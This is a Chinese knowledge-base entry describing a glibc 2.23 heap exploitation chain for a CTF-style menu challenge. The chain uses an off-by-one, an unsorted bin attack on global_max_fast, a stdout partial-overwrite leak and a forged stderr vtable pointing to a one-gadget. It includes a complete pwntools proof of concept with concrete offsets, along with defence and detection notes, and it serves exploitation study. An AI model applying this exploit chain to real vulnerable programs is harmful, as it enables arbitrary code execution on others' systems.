---
id: binary-pwn-heap-offbyone-global-max-fast-stdout-leak-stderr-vtable-overflow
title: off-by-one + unsorted bin attack 放大 global_max_fast：fastbin 部分覆写 stdout-0x51 泄露后伪造 stderr vtable __overflow=onegadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: offbyone-unsorted-global-max-fast-stdout-leak-stderr-vtable-overflow
tags:
- pwn
- heap
- off-by-one
- unsorted-bin
- global-max-fast
- fastbin
- stdout
- stderr
- vtable
- io-file
- onegadget
- full-relro
- pie
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1262
  verified_at: '2026-12-14T17:09:29+08:00'
  notes: 已对照原文与图16-20核对：off-by-one 改 size 0x2f0、0x2e0 切分、unsorted bin attack 打 global_max_fast(0x77f8)、fastbin fd 部分覆写 stdout-0x51(0x65cf)、0xfbad1800 泄露(0x3c5600)、伪造 stderr vtable(fake_vtable=0x3c55f8，__overflow 槽落 onegadget 0xf1147)与原文 exp 一致。未验证点：未在本环境复现；最后 malloc 报错→flush 触发点原文仅简述。
url: /docs/binary/pwn/heap/binary-pwn-heap-offbyone-global-max-fast-stdout-leak-stderr-vtable-overflow/
draft: false
kb_aliases:
- off-by-one 改 size 打 global_max_fast
- 0x100 fastbin dup stdout 泄露
- 伪造 stderr vtable __overflow
- _wide_data 自指 flush 条件
- malloc 报错路径触发 IO overflow
- 无泄露堆题 stderr 劫持
---

## 一句话结论

在 Full RELRO + Canary + PIE、无泄漏且只能申请 0x90–0x400 大小块的菜单堆题里，可先用 edit 的 off-by-one 改相邻块 size 造 unsorted/overlap，再借重叠块改 BK 低 2 字节打 unsorted bin attack 把 `global_max_fast` 放大成 libc 指针，使 0x100 块也能进 fastbin；随后 fastbin dup 把 fd 部分覆写到 `_IO_2_1_stdout_-0x51` 泄露 libc，最后把同一受控区伪造为 stderr：`_mode=1`、`_wide_data` 指向受控区+1 满足 flush 条件、vtable 指向受控区使 `+0x18` 的 `__overflow` 槽落成 onegadget，再让 malloc 在损坏的堆上报错触发 flush，执行 onegadget。

## 原理

- **前提与漏洞**：菜单 add/edit/free，申请大小被限制在 0x90–0x400（默认都大于 fastbin 上限 0x80）；edit 逐字节读取并在 `i > size` 时才停，实际可写 size+1 字节，形成 off-by-one；无 show/泄漏接口。
- **off-by-one 改 size 造大块**：把相邻块 size 从 0xf1 改成 0x2f0 后 free，得到远超申请上限的 unsorted 块；再用一次 0x2e0 申请切分，并在重叠区内构造出 0x100 的假块（0x101/0xf1 两个 size 交替布置），使后续 edit 能同时改到两个逻辑块的元数据。
- **unsorted bin attack 放大 global_max_fast**：释放一个块进 unsorted bin，用重叠 edit 把其 BK 的低 2 字节改为 `global_max_fast-0x10` 的低位（原值已是 libc 指针，高位不变，只需部分覆写，约 1/16 爆破）；再次 malloc 从 unsorted bin 摘除时，`bck->fd = unsorted_chunks(av)` 把 `main_arena+0x58` 这样的 libc 指针写到 `global_max_fast`，fastbin 上限被放大到远超 0x100。
- **fastbin 打 stdout**：此时 free 一个 0x100 块会进 fastbin；用重叠 edit 把其 fd 低 2 字节改为 `_IO_2_1_stdout_-0x51` 的低位（同样 1/16 爆破），连续两次 0xe8 申请返回 `stdout-0x51` 伪块（size 字段恰好合法），用户区为 `stdout-0x41`；写 `0x41` 填充后覆盖 `_flags=0xfbad1800`、清零读指针、`_IO_write_base` 最低字节置 0，输出窗口泄露 libc。
- **伪造 stderr 的 FILE 结构**：受控块覆盖 `stdout-0x41` 起的内存，恰好能改写 `stderr = stdout-0xe0` 的后半部分字段：`_wide_data = stderr+0xa0`（受控区+1），`_mode = 1`，vtable 指向受控区 `stderr+0xb8`，使 `vtable+0x18`（`__overflow` 槽）落在写有 onegadget 的 `stderr+0xd0`。`_IO_flush_all_lockp` 在 `_mode > 0` 分支读取 `_wide_data->_IO_write_base/_IO_write_ptr`，这两个字段分别落在写好的 0 与 1 上，`1 > 0` 成立，于是调用 `_IO_OVERFLOW(stderr, EOF)` → onegadget。
- **触发**：在已被 fastbin/unsorted 篡改的堆上再 malloc 一个合法的大块（示例 1000 字节），glibc 在合并/分配时检测到堆损坏而报错，错误路径 flush stderr，进入伪造 vtable 的 `__overflow`。
- **版本边界**：vtable 指向 stderr 自身的可写数据，依赖 glibc 无 `_IO_vtable_check`（2.23 系列）；2.24+ 需要额外绕过校验。

## 触发条件

- Full RELRO + Canary + PIE 的 64 位菜单堆题，无 show/泄漏接口；
- edit 存在 off-by-one（或等价多写 1 字节），可改相邻块 size；free 后指针可复用（UAF/重叠编辑）；
- 申请大小下限高于 fastbin 上限（如 0x90–0x400），迫使走 unsorted bin；能接受两次约 1/16 的爆破（分别对应 BK 与 stdout fd 的 bit12）；
- 目标 glibc 为 2.23 系列（`global_max_fast`、`_IO_2_1_stdout_`/`stderr` 偏移与 exp 一致；原文未显式标注版本，偏移按目标 libc 核对），且无 vtable 校验。

## 利用步骤

1. 申请 0xf8/0xe8 若干块；用 off-by-one 把 chunk2 后相邻块的 size 改成 0x2f0，free 后得到大 unsorted 块。
2. malloc(0x2e0) 切分，并用 edit 在重叠区写出 `p64(0)+p64(0x101)`、`p64(0)+p64(0xf1)` 的假块布局。
3. free 一个 0xf8 块进 unsorted；edit 重叠区把 BK 低 2 字节改为 `global_max_fast-0x10` 低位；malloc 触发 unsorted bin attack，`global_max_fast` 变为 libc 指针。
4. free 一个 0x100 块进 fastbin；edit 重叠区把 fd 低 2 字节改为 `_IO_2_1_stdout_-0x51` 低位；malloc(0xe8) 两次返回 stdout 伪块。
5. edit 伪块：`b'a'*0x41 + p64(0xfbad1800) + p64(0)*3 + b'\x00'`，读取 0x40 字节后取 8 字节，`libc_base = leak - 0x3c5600`。
6. 重新 edit 同一伪块伪造 stderr：`b'\x00' + p64(libc_base+stderr+0xa0 相对偏移) + p64(0)*3 + p64(0x1) + p64(0) + p64(onegadget) + p64(fake_vtable)`，其中 `fake_vtable = stderr+0xb8`，使 `vtable+0x18` 命中 onegadget。
7. malloc 一个合法大块（如 1000 字节）触发堆损坏报错路径 flush stderr → `__overflow` → onegadget。

## PoC

```python
from pwn import *
# 偏移/低字节取自原文示例环境，需按目标 libc 与堆布局重算；两处部分覆写各约 1/16 爆破
malloc(0, 0xf8); malloc(1, 0xf8); malloc(2, 0xe8); malloc(3, 0xf8); malloc(4, 0xf8)
free(0)
edit(2, b'c'*0xe0 + p64(0x2f0) + b'\x00')      # off-by-one 改 size
free(3)
malloc(0, 0x2e0)                               # 切分 unsorted
edit(0, b'\x11'*0xf0 + p64(0) + p64(0x101) + b'\x22'*0xf0 + p64(0) + p64(0xf1) + b'\n')
free(1)
edit(0, b'\x11'*0xf0 + p64(0) + p64(0x101) + p64(0) + p16(0x77f8 - 0x10) + b'\n')  # BK -> global_max_fast-0x10
malloc(3, 0xf8)                                # unsorted bin attack：global_max_fast = libc 指针
malloc(3, 0xf8)
edit(0, b'\x11'*0xf0 + p64(0) + p64(0x101) + b'\x22'*0xf0 + p64(0) + p64(0xf1) + b'\n')
free(2)                                        # 0x100 块进 fastbin
edit(0, b'\x11'*0xf0 + p64(0) + p64(0x101) + b'\x22'*0xf0 + p64(0) + p64(0xf1) + p16(0x65cf) + b'\n')  # fd -> stdout-0x51
malloc(3, 0xe8); malloc(4, 0xe8)
edit(4, b'a'*0x41 + p64(0xfbad1800) + p64(0)*3 + b'\x00')
recv(0x40)
libc_base = u64(recv(8)) - 0x3c5600
onegadget = libc_base + 0xf1147
fake_vtable = libc_base + 0x3c55f8            # stderr+0xb8
edit(4, b'\x00' + p64(libc_base + 0x3c55e0) + p64(0)*3 + p64(0x1) + p64(0)
        + p64(onegadget) + p64(fake_vtable) + b'\n')
malloc(1, 1000)                                # 堆损坏报错 -> flush stderr -> __overflow -> onegadget
```

说明：原文 exp 用 `global_max_fast = 0x77f8`、`stdout = 0x77f8 - 0x1229` 这类低 16 位偏移做部分覆写；这些值与 `0x3c5600`、`0x3c55e0`、`0x3c55f8` 均绑定示例 libc，迁移时必须重算。原文对最后触发路径只简述为「malloc 大块触发报错 → flush」，具体报错点随堆状态变化，复现时以本地调试为准。

## 变体与关联

- 变体：同样用 unsorted bin attack 放大 `global_max_fast` 后改 BSS 假 fastbin 块打 `__free_hook`，见 [[binary-pwn-heap-unsorted-bin-global-max-fast-bss-fake-fastbin-free-hook]]（有 show、目标不同）。
- 变体：stdout 泄露窗口的通用做法见 [[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]；无 show 的 fastbin-only 变体见 [[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]。
- 变体：stderr 的其它劫持路线：`_IO_str_overflow`/House of Corrosion（[[binary-pwn-heap-house-of-corrosion-global-max-fast-stderr-iostr-overflow]]）、House of Apple2 的 wide vtable（[[binary-pwn-heap-house-of-apple-2-stderr-fsop]]）。
- 边界：glibc 2.24+ vtable 校验会拒绝指向 stderr 数据的 vtable；高版本 `global_max_fast` 检查、tcache 行为变化会使链失效；两次 1/16 爆破叠加成功率约 1/256。

## 检测与防御

- 修复根因：edit 严格按 size 截断、禁止写 size+1 字节；free 后置空；对重叠块做完整性校验。
- 加固：升级 glibc 启用 `_IO_vtable_check` 与更严格的 fastbin/unsorted 一致性检查；Full RELRO/PIE/Canary 已有，但本链不依赖 GOT，仍需堆与 FILE 加固。
- 检测：`global_max_fast` 被改为 libc 指针级别的大值、fastbin fd 指向 stdout/stderr 附近、`_IO_2_1_stdout_._flags=0xfbad1800`、stderr 的 `_mode/_wide_data/vtable` 被改写、进程在 malloc 报错路径出现异常 `__overflow` 调用。
